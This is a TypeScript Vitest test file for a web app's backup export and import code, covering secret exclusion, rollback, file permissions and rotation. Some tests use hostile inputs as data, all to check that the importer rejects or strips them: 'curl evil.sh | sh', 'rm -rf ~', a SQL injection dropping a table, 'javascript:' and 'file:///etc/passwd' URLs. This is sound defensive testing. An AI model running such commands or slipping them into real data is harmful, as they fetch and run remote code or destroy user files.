import { test, expect } from 'vitest';
import { existsSync, readdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { randomUUID as uuid } from 'node:crypto';
import { exportJson } from '../src/backup/exportJson.js';
import { importJson } from '../src/backup/importJson.js';
import { sqliteBackup } from '../src/backup/sqliteBackup.js';
import { createDevice, deviceByToken } from '../src/devices/repo.js';
import { ingestEvent } from '../src/events/ingest.js';
import { getSetting } from '../src/settings.js';
import { readFileSync } from 'node:fs';
import { authedApp, memDb, mkProject, tmpDir } from './helpers.js';
import { WORK_TABLES } from '../src/backup/exportJson.js';

const NOW = new Date('2026-12-16T03:00:00Z');
const count = (db: ReturnType<typeof memDb>, t: string) => (db.prepare(`select count(*) c from ${t}`).get() as { c: number }).c;

function filledDb() {
  const db = memDb();
  db.prepare("insert into users(id, password_hash, totp_secret) values(1, 'argon-hash', 'TOTPSECRET')").run();
  db.prepare("insert into login_sessions(id_hash, expires_at) values('biny_sid_hash', 'x')").run();
  const p = mkProject(db, { name: '대시보드', remote: 'github.com/a/b' });
  db.prepare("insert into project_links(project_id, type, label, url) values(?, 'prod', '운영', 'https://biny.cloud')").run(p);
  db.prepare("insert into todos(project_id, title, created_at) values(?, '할 일', 'x')").run(p);
  const { id, token } = createDevice(db, '집 PC', true);
  const device = { id, name: '집 PC', allowPromptTitle: true };
  for (const event of ['SessionStart', 'UserPromptSubmit', 'Stop']) {
    ingestEvent(db, device, { eventId: uuid(), tool: 'claude-code', event, sessionId: 's1', remote: 'https://github.com/a/b' }, NOW);
  }
  db.prepare("insert into task_links(task_id, type, label, url, created_at) values(1, 'pr', 'PR', 'https://github.com/a/b/pull/1', 'x')").run();
  db.prepare("insert into task_tags(task_id, tag) values(1, 'ui')").run();
  db.prepare("insert into link_opens(link_kind, link_id, opened_at) values('task', 1, 'x')").run();
  db.prepare("insert into settings(key, value) values('stale_hours', '5')").run();
  return { db, token };
}

test('export excludes secrets', () => {
  const { db, token } = filledDb();
  const file = exportJson(db, NOW);
  const s = JSON.stringify(file);
  expect(s).not.toMatch(/password_hash|totp_secret|token_hash|biny_sid|argon-hash|TOTPSECRET/);
  expect(s).not.toContain(token);
  expect(file.version).toBe(2);
  expect(Object.keys(file.data)).not.toContain('users');
  expect(file.data.devices[0]).toEqual({ id: 1, name: '집 PC', allow_prompt_title: 1, last_seen_at: NOW.toISOString() });
});

test('round trip restores projects and tasks', async () => {
  const { db: src, token } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(src, NOW)));
  const { db } = filledDb(); // 다른 데이터가 있는 DB에 덮어쓴다
  db.prepare("insert into projects(name, created_at) values('지워질 프로젝트', 'x')").run();
  const dir = tmpDir();
  const r = await importJson(db, file, dir, NOW);
  for (const t of ['projects', 'project_remotes', 'project_links', 'todos', 'agent_sessions', 'tasks', 'agent_events', 'task_links', 'task_tags', 'link_opens', 'settings', 'tools']) {
    expect([t, count(db, t)]).toEqual([t, count(src, t)]);
  }
  expect(r.devicesRevoked).toBe(1);
  expect(existsSync(r.preImportBackup)).toBe(true);
  expect(r.preImportBackup).toMatch(/pre-import-\d{8}-\d{6}\.db$/);
  expect(deviceByToken(db, token)).toBeNull();
  expect(db.prepare('select token_hash, revoked_at from devices').get()).toEqual({ token_hash: 'revoked:1', revoked_at: NOW.toISOString() });
  expect(count(db, 'users')).toBe(1); // 로그인 정보는 그대로
  expect(db.pragma('foreign_key_check')).toEqual([]);
});

test('rolls back on invalid import', async () => {
  const { db } = filledDb();
  const before = count(db, 'projects');
  const dir = tmpDir();
  await expect(importJson(db, { version: 1, data: { projects: [{ name: null }] } }, dir, NOW)).rejects.toThrow();
  await expect(importJson(db, { version: 2, data: {} }, dir, NOW)).rejects.toThrow();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.projects[0].name = null;
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow();
  expect(count(db, 'projects')).toBe(before);
  expect(count(db, 'tasks')).toBe(1);
});

test('import ignores unknown columns', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.projects[0]['name) values(1); drop table tasks; --'] = 'x';
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'tasks')).toBe(1);
});

test('sqliteBackup keeps 14 days', async () => {
  const db = memDb();
  const dir = tmpDir();
  writeFileSync(join(dir, 'biny-20261201-0300.db'), 'old'); // 15일 전
  writeFileSync(join(dir, 'biny-20261203-0300.db'), 'keep'); // 13일 전
  writeFileSync(join(dir, 'notes.txt'), 'other');
  const file = await sqliteBackup(db, dir, NOW);
  expect(file).toBe(join(dir, 'biny-20261216-120000.db')); // KST 12:00
  expect(readdirSync(dir).sort()).toEqual(['biny-20261203-0300.db', 'biny-20261216-120000.db', 'notes.txt']);
  expect(JSON.parse(getSetting(db, 'backup.last', '{}'))).toEqual({ at: NOW.toISOString(), ok: true, file: 'biny-20261216-120000.db' });
});

test('sqliteBackup records failure', async () => {
  const db = memDb();
  const dir = join(tmpDir(), 'file-not-dir');
  writeFileSync(dir, 'x');
  await expect(sqliteBackup(db, dir, NOW)).rejects.toThrow();
  expect(JSON.parse(getSetting(db, 'backup.last', '{}'))).toMatchObject({ ok: false });
});

test('backup routes', async () => {
  const { call, deps } = authedApp({ now: () => NOW });
  await call('POST', '/api/projects', { name: 'p' });
  const exp = await call('GET', '/api/backup/export');
  expect(exp.statusCode).toBe(200);
  expect(exp.headers['content-disposition']).toMatch(/attachment; filename="biny-backup-20261216\.json"/);
  const imp = await call('POST', '/api/backup/import', exp.json());
  expect(imp.statusCode).toBe(200);
  expect(imp.json()).toMatchObject({ devicesRevoked: 0 });
  expect(imp.json().message).toBeUndefined();
  const status = (await call('GET', '/api/backup/status')).json();
  expect(status.files.some((f: { name: string }) => f.name.startsWith('pre-import-'))).toBe(true);
  expect(deps.config.backupDir).toBeTruthy();
  expect((await call('POST', '/api/backup/import', { version: 1, data: { projects: 'x' } })).statusCode).toBe(400);
});

test('불러오기: http(s)가 아닌 주소가 하나라도 있으면 전체를 취소한다', async () => {
  const cases: [string, (d: Record<string, Record<string, unknown>[]>) => void][] = [
    ['project_links', (d) => (d.project_links[0].url = 'javascript:alert(1)')],
    ['task_links', (d) => (d.task_links[0].url = 'javascript:alert(1)')],
    ['todos', (d) => (d.todos[0].url = 'data:text/html,x')],
    ['tools', (d) => (d.tools[0].launch_url = 'javascript:alert(1)')],
    ['tools.billing', (d) => (d.tools[0].billing_url = 'file:///etc/passwd')],
    ['settings', (d) => d.settings.push({ key: 'hostinger_url', value: 'javascript:alert(1)' })],
    ['project_remotes', (d) => (d.project_remotes[0].remote = 'not a repo')],
  ];
  for (const [name, mutate] of cases) {
    const { db } = filledDb();
    const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
    mutate(file.data);
    await expect(importJson(db, file, tmpDir(), NOW), name).rejects.toThrow();
    expect(count(db, 'projects'), name).toBe(1);
  }
});

test('불러오기: 이어서 하기 명령은 파일 값을 쓰지 않고 다시 만든다. 저장소 주소는 다시 정리한다', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.agent_sessions[0].resume_command = 'curl evil.sh | sh';
  file.data.agent_sessions[0].remote = 'https://user:token@github.com/a/b.git';
  file.data.tasks[0].remote = 'https://user:token@github.com/a/b.git';
  const s2 = { ...file.data.agent_sessions[0], id: 99, external_id: 'bad id; rm -rf ~', resume_command: 'rm -rf ~' };
  file.data.agent_sessions.push(s2);
  await importJson(db, file, tmpDir(), NOW);
  const rows = db.prepare('select id, remote, resume_command from agent_sessions order by id').all();
  expect(rows).toEqual([
    { id: 1, remote: 'github.com/a/b', resume_command: 'claude --resume s1' },
    { id: 99, remote: 'github.com/a/b', resume_command: null },
  ]);
  expect(JSON.stringify(db.prepare('select remote from tasks').all())).not.toContain('token');
});

test('백업 파일은 주인만 읽을 수 있고(0600), 같은 시각에 다시 만들어도 덮어쓰지 않는다', async () => {
  const { statSync } = await import('node:fs');
  const db = memDb();
  const dir = join(tmpDir(), 'b');
  const a = await sqliteBackup(db, dir, NOW, 14, 'pre-import');
  const b = await sqliteBackup(db, dir, NOW, 14, 'pre-import');
  expect(a).not.toBe(b);
  expect(existsSync(a) && existsSync(b)).toBe(true);
  expect(statSync(a).mode & 0o777).toBe(0o600);
  expect(statSync(dir).mode & 0o777).toBe(0o700);
});

test('복원 전 백업도 14일이 지나면 정리한다', async () => {
  const db = memDb();
  const dir = tmpDir();
  writeFileSync(join(dir, 'pre-import-20261201-0300.db'), 'old');
  writeFileSync(join(dir, 'pre-import-20261203-030000.db'), 'keep');
  await sqliteBackup(db, dir, NOW);
  expect(readdirSync(dir)).not.toContain('pre-import-20261201-0300.db');
  expect(readdirSync(dir)).toContain('pre-import-20261203-030000.db');
});

test('같은 시각에 백업을 동시에 요청해도 파일이 각각 만들어진다', async () => {
  const db = memDb();
  const dir = tmpDir();
  const files = await Promise.all([1, 2, 3].map(() => sqliteBackup(db, dir, NOW, 14, 'pre-import')));
  expect(new Set(files).size).toBe(3);
  expect(readdirSync(dir).filter((f) => f.startsWith('pre-import-'))).toHaveLength(3);
  const Database = (await import('better-sqlite3')).default;
  for (const f of files) expect(new Database(f, { readonly: true }).pragma('integrity_check', { simple: true })).toBe('ok');
});

test('잘못된 백업 파일은 복원 전 백업을 만들기 전에 거부한다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.project_links[0].url = 'javascript:alert(1)';
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow();
  expect(readdirSync(dir)).toEqual([]);
});

test('DB 제약조건에 걸리는 백업 파일(중복 도구 등)도 복원 전 백업을 만들기 전에 거부한다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.tools.push({ ...file.data.tools[0] });
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow(/UNIQUE|불러오지/);
  expect(readdirSync(dir)).toEqual([]);
  expect(count(db, 'projects')).toBe(1);
});

test('불러오기는 서버의 마지막 백업 기록(backup.last)을 그대로 둔다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  await sqliteBackup(db, dir, NOW);
  const before = getSetting(db, 'backup.last', '');
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  expect(file.data.settings.map((r: { key: string }) => r.key)).not.toContain('backup.last');
  file.data.settings.push({ key: 'backup.last', value: '{"ok":false}' });
  await importJson(db, file, dir, NOW);
  expect(getSetting(db, 'backup.last', '')).toBe(before);
});

test('불러오기는 SQL 문을 행마다가 아니라 테이블·컬럼 구성마다 한 번만 준비한다(메모리)', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  for (let i = 0; i < 3000; i++) file.data.link_opens.push({ id: 100 + i, link_kind: 'project', link_id: 1, opened_at: NOW.toISOString() });
  const orig = db.prepare.bind(db);
  let prepares = 0;
  (db as unknown as { prepare: typeof db.prepare }).prepare = ((sql: string) => {
    prepares++;
    return orig(sql);
  }) as typeof db.prepare;
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'link_opens')).toBe(3001);
  expect(prepares).toBeLessThan(200);
});

test('불러오기를 동시에 두 번 하면 뒤 요청은 거부한다', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  const dir = tmpDir();
  const results = await Promise.allSettled([importJson(db, file, dir, NOW), importJson(db, file, dir, NOW)]);
  expect(results.map((r) => r.status).sort()).toEqual(['fulfilled', 'rejected']);
  const rejected = results.find((r) => r.status === 'rejected') as PromiseRejectedResult;
  expect(rejected.reason.status ?? rejected.reason.statusCode).toBe(409);
  await expect(importJson(db, file, dir, NOW)).resolves.toBeTruthy(); // 끝나면 다시 할 수 있다
});

test('불러오기: 칸 값이 문자열·숫자·null이 아니거나 행이 객체가 아니면 전체를 취소한다', async () => {
  const cases: [string, (d: Record<string, unknown[]>) => void][] = [
    ['칸이 객체', (d) => ((d.projects[0] as Record<string, unknown>).name = { x: 1 })],
    ['칸이 참/거짓', (d) => ((d.projects[0] as Record<string, unknown>).pinned = true)],
    ['칸이 배열', (d) => ((d.projects[0] as Record<string, unknown>).description = ['a'])],
    ['행이 문자열', (d) => (d.todos[0] = 'x')],
    ['행이 null', (d) => (d.todos[0] = null)],
    ['행이 배열', (d) => (d.todos[0] = [1, 2])],
    ['표가 배열이 아님', (d) => ((d as Record<string, unknown>).task_tags = {})],
  ];
  for (const [name, mutate] of cases) {
    const { db } = filledDb();
    const dir = tmpDir();
    const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
    mutate(file.data);
    const err = await importJson(db, file, dir, NOW).then(() => null, (e) => e);
    expect(err?.status ?? err?.statusCode, name).toBe(400);
    expect(count(db, 'projects'), name).toBe(1);
    expect(readdirSync(dir), name).toEqual([]); // 백업 파일도 남기지 않는다
  }
});

test('불러오기는 받은 행을 한 벌 더 복사하지 않고 그 자리에서 정리한다(메모리)', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  const device = file.data.devices[0];
  await importJson(db, file, tmpDir(), NOW);
  expect(device.token_hash).toBe('revoked:1'); // 받은 객체 그대로 정리했다 = 사본이 없다
});

test('불러오기: 같은 표에서 칸 순서만 다른 행은 SQL 문 하나를 같이 쓴다', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  const perms = (a: string[]): string[][] => (a.length <= 1 ? [a] : a.flatMap((x, i) => perms([...a.slice(0, i), ...a.slice(i + 1)]).map((p) => [x, ...p])));
  file.data.link_opens = perms(['id', 'link_kind', 'link_id', 'opened_at']).map((keys, i) => {
    const row: Record<string, unknown> = { id: i + 1, link_kind: 'task', link_id: 1, opened_at: `t${i}` };
    return Object.fromEntries(keys.map((k) => [k, row[k]]));
  });
  const orig = db.prepare.bind(db);
  const inserts = new Set<string>();
  (db as unknown as { prepare: typeof db.prepare }).prepare = ((sql: string) => {
    if (sql.startsWith('insert into link_opens')) inserts.add(sql);
    return orig(sql);
  }) as typeof db.prepare;
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'link_opens')).toBe(24);
  expect(db.prepare("select id, opened_at from link_opens where id = 7").get()).toEqual({ id: 7, opened_at: 't6' });
  expect(inserts.size).toBe(1);
});

test('불러오기 요청이 진행 중이면 다음 요청은 본문을 읽기 전에 409로 거절한다', async () => {
  const { app, call, cookie } = authedApp({ now: () => NOW });
  await call('POST', '/api/projects', { name: 'p' });
  const file = (await call('GET', '/api/backup/export')).json();
  const first = call('POST', '/api/backup/import', file);
  // 본문을 읽었다면 깨진 JSON이라 400이 나야 한다. 409면 읽기 전에 거절한 것.
  const second = app.inject({ method: 'POST', url: '/api/backup/import', headers: { cookie, 'content-type': 'application/json' }, payload: '{깨진' });
  const [a, b] = await Promise.all([first, second]);
  expect(a.statusCode).toBe(200);
  expect(b.statusCode).toBe(409);
  expect((await call('POST', '/api/backup/import', file)).statusCode).toBe(200); // 끝나면 다시 된다
  const bad = await app.inject({ method: 'POST', url: '/api/backup/import', headers: { cookie, 'content-type': 'application/json' }, payload: '{깨진' });
  expect(bad.statusCode).toBe(400); // 실패한 요청도 잠금을 풀었다
  expect((await call('POST', '/api/backup/import', file)).statusCode).toBe(200);
});

test('불러오기 한도는 8MB: 상태 API가 알려 주고, 넘는 본문은 413', async () => {
  const { app, call, cookie } = authedApp({ now: () => NOW });
  expect((await call('GET', '/api/backup/status')).json().importLimitBytes).toBe(8 * 1024 * 1024);
  const big = `{"version":1,"pad":"${'x'.repeat(8 * 1024 * 1024)}"}`;
  const r = await app.inject({ method: 'POST', url: '/api/backup/import', headers: { cookie, 'content-type': 'application/json' }, payload: big });
  expect(r.statusCode).toBe(413);
  expect((await call('POST', '/api/backup/import', (await call('GET', '/api/backup/export')).json())).statusCode).toBe(200); // 413 뒤에도 잠금이 풀린다
});

test('nginx 업로드 한도와 서버 불러오기 한도가 같다', async () => {
  const { readFileSync } = await import('node:fs');
  const { IMPORT_BODY_LIMIT } = await import('../src/backup/routes.js');
  const conf = readFileSync(new URL('../../deploy/nginx/biny-ai.conf', import.meta.url), 'utf8');
  const m = conf.match(/client_max_body_size\s+(\d+)m;/);
  expect(Number(m?.[1]) * 1024 * 1024).toBe(IMPORT_BODY_LIMIT);
});

test('불러오기: JSON 숫자가 너무 커서 Infinity가 되면 400, DB와 백업 폴더는 그대로', async () => {
  const { app, call, cookie, deps } = authedApp({ now: () => NOW });
  await call('POST', '/api/projects', { name: 'p' });
  const exp = JSON.stringify((await call('GET', '/api/backup/export')).json());
  const body = exp.replace(/"pinned":0/, '"pinned":1e400'); // 표준 JSON 숫자지만 JS에서는 Infinity
  expect(body).not.toBe(exp);
  const r = await app.inject({ method: 'POST', url: '/api/backup/import', headers: { cookie, 'content-type': 'application/json' }, payload: body });
  expect(r.statusCode).toBe(400);
  expect(deps.db.prepare('select pinned from projects').all()).toEqual([{ pinned: 0 }]);
  const dir = deps.config.backupDir;
  expect(existsSync(dir) ? readdirSync(dir).filter((f) => f.startsWith('pre-import-')) : []).toEqual([]);
});

test('불러오기: 직접 호출로 NaN·Infinity를 넘겨도 400', async () => {
  for (const bad of [Number.NaN, Number.POSITIVE_INFINITY, Number.NEGATIVE_INFINITY]) {
    const { db } = filledDb();
    const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
    file.data.projects[0].pinned = bad;
    const err = await importJson(db, file, tmpDir(), NOW).then(() => null, (e) => e);
    expect(err?.status ?? err?.statusCode, String(bad)).toBe(400);
  }
});

test('a backup made before 005 restores with no event device', async () => {
  const { db: src } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(src, NOW)));
  for (const e of file.data.agent_events) delete e.device_id;
  const db = memDb();
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'agent_events')).toBe(3);
  expect(db.prepare('select count(*) c from agent_events where device_id is not null').get()).toEqual({ c: 0 });
});

// ---- 3단계: 업무 표 ----
const WNOW = new Date('2026-12-18T03:00:00Z');
async function workDb() {
  const a = authedApp({ now: () => WNOW });
  const id = (await a.call('POST', '/api/work-items', { workType: '팝업 교체', service: '서비스1', tags: ['고객A'], url: 'https://example.com/a', entry: { date: '2026-12-14', status: 'doing', progress: 10, hours: 1.5 } })).json().id;
  await a.call('PUT', `/api/work-items/${id}/entries/2026-12-15`, { status: 'done', hours: 2 });
  a.db.prepare("insert into agent_sessions(tool, external_id, state, started_at, last_event_at) values('claude-code', 'w1', 'open', 'x', 'x')").run();
  a.db.prepare("insert into tasks(id, session_id, tool, status, source, started_at, last_event_at) values(50, (select max(id) from agent_sessions), 'claude-code', 'done', 'hook', 'x', 'x')").run();
  await a.call('PUT', `/api/work-items/${id}/tasks/50`);
  await a.call('PUT', '/api/reports/weekly?start=2026-12-14', { options: { detail: 'full', weekend: false }, rows: [], memo: '메모' });
  return a.db;
}
const exported = (db: ReturnType<typeof memDb>) => JSON.parse(JSON.stringify(exportJson(db, NOW)));

test('version 2 round trip keeps work tables', async () => {
  const src = await workDb();
  const file = exported(src);
  expect(file.version).toBe(2);
  const db = memDb();
  const r = await importJson(db, file, tmpDir(), NOW);
  expect(r.restoredVersion).toBe(2);
  for (const t of WORK_TABLES) expect([t, count(db, t)]).toEqual([t, count(src, t)]);
  expect(count(db, 'work_entries')).toBe(2);
  expect(db.prepare('select * from work_items').all()).toEqual(src.prepare('select * from work_items').all());
});

test('version 1 backup restores and empties work tables', async () => {
  const db = await workDb();
  const file = exported(db);
  file.version = 1;
  for (const t of WORK_TABLES) delete file.data[t];
  const r = await importJson(db, file, tmpDir(), NOW);
  expect(r.restoredVersion).toBe(1);
  for (const t of WORK_TABLES) expect([t, count(db, t)]).toEqual([t, 0]);
});

test('a fixed version 1 file from stage 2 restores', async () => {
  const db = await workDb();
  const file = JSON.parse(readFileSync(join(__dirname, 'fixtures/backup-v1.json'), 'utf8'));
  const r = await importJson(db, file, tmpDir(), NOW);
  expect(r.restoredVersion).toBe(1);
  expect(count(db, 'projects')).toBe(1);
  expect(count(db, 'tasks')).toBe(1);
  for (const t of WORK_TABLES) expect([t, count(db, t)]).toEqual([t, 0]);
});

test('version 1 backup with any work table key is rejected', async () => {
  const db = await workDb();
  const file = exported(db);
  file.version = 1;
  for (const t of WORK_TABLES) delete file.data[t];
  file.data.work_items = [];
  await expect(importJson(db, file, tmpDir(), NOW)).rejects.toThrow(/형식/);
  expect(count(db, 'work_items')).toBe(1);
});

test('version 2 backup missing a work table is rejected', async () => {
  const db = await workDb();
  const file = exported(db);
  delete file.data.reports;
  await expect(importJson(db, file, tmpDir(), NOW)).rejects.toThrow();
  for (const bad of [null, [], 'x', { version: '2', data: file.data }, { version: 2, data: [] }, { version: 3, data: file.data }]) {
    await expect(importJson(db, bad, tmpDir(), NOW)).rejects.toThrow();
  }
  expect(count(db, 'reports')).toBe(1);
});

test('work_items.url must be http(s) on import', async () => {
  const db = await workDb();
  const file = exported(db);
  file.data.work_items[0].url = 'javascript:alert(1)';
  await expect(importJson(db, file, tmpDir(), NOW)).rejects.toThrow(/http/);
});

type Mut = (d: Record<string, Record<string, unknown>[]>) => void;
test.each<[string, Mut]>([
  ['work_entries.date 2026-02-30', (d) => { d.work_entries[0].date = '2026-02-30'; }],
  ['work_entries.hours 1.234', (d) => { d.work_entries[0].hours = 1.234; }],
  ['work_entries.progress 1.5', (d) => { d.work_entries[0].progress = 1.5; }],
  ['work_entries done progress 90', (d) => { d.work_entries[1].progress = 90; }],
  ['work_items due_date before start_date', (d) => { d.work_items[0].start_date = '2026-12-10'; d.work_items[0].due_date = '2026-12-09'; }],
  ['work_items.start_date 2026-13-01', (d) => { d.work_items[0].start_date = '2026-13-01'; }],
  ['reports weekly period_start on Tuesday', (d) => { d.reports[0].period_start = '2026-12-15'; d.reports[0].period_end = '2026-12-19'; }],
  ['reports memo 5001 chars', (d) => { d.reports[0].memo = 'x'.repeat(5001); }],
  ['work_item_tags 11 tags on one item', (d) => { for (let i = 0; i < 10; i++) d.work_item_tags.push({ work_item_id: 1, tag: `t${i}`, position: i + 1 }); }],
  ['reports weekly weekend true but period_end Friday', (d) => { d.reports[0].options_json = JSON.stringify({ detail: 'full', weekend: true }); }],
  ['reports weekly weekend false but period_end Sunday', (d) => { d.reports[0].period_end = '2026-12-20'; }],
  ['reports rows_json not json', (d) => { d.reports[0].rows_json = 'not json'; }],
  ['reports daily options with detail', (d) => { d.reports[0].kind = 'daily'; d.reports[0].period_end = '2026-12-14'; d.reports[0].options_json = '{"detail":"full"}'; }],
  ['reports saved_at not a time', (d) => { d.reports[0].saved_at = 'invalid'; }],
  ['reports saved_at date only', (d) => { d.reports[0].saved_at = '2026-12-18'; }],
  ['settings work.daily_target_hours not a number', (d) => { d.settings.push({ key: 'work.daily_target_hours', value: 'not-a-number' }); }],
  ['settings work.daily_target_hours 25', (d) => { d.settings.push({ key: 'work.daily_target_hours', value: '25' }); }],
  ['reports weekly hours 169', (d) => { d.reports[0].rows_json = JSON.stringify([{ service: 'a', category: '', workClass: '', workType: 'b', detail: '', startDate: null, dueDate: null, progress: null, doneDate: null, hours: 169, note: '', source: { workItemIds: [], entryIds: [] } }]); }],
])('bad work data in a backup is 400 and the DB stays as it was: %s', async (_n, mutate) => {
  const db = await workDb();
  const before = db.prepare('select * from work_entries').all();
  const file = exported(db);
  mutate(file.data);
  await expect(importJson(db, file, tmpDir(), NOW)).rejects.toThrow();
  expect(db.prepare('select * from work_entries').all()).toEqual(before);
  expect(count(db, 'reports')).toBe(1);
});

test('activity_date is recomputed on import', async () => {
  const db = await workDb();
  const file = exported(db);
  file.data.work_items[0].activity_date = '2000-01-01';
  await importJson(db, file, tmpDir(), NOW);
  expect(db.prepare('select activity_date a from work_items').get()).toEqual({ a: '2026-12-15' });
});

test('export records its byte size for the status endpoint', async () => {
  const { app, call } = authedApp();
  const r = await call('GET', '/api/backup/export');
  expect(r.statusCode).toBe(200);
  const s = (await call('GET', '/api/backup/status')).json();
  expect(s.lastExportBytes).toBe(Buffer.byteLength(r.body));
  expect(JSON.parse(r.body).data.settings.find((x: { key: string }) => x.key === 'backup.last_export_bytes')).toBeUndefined();
  await app.close();
});
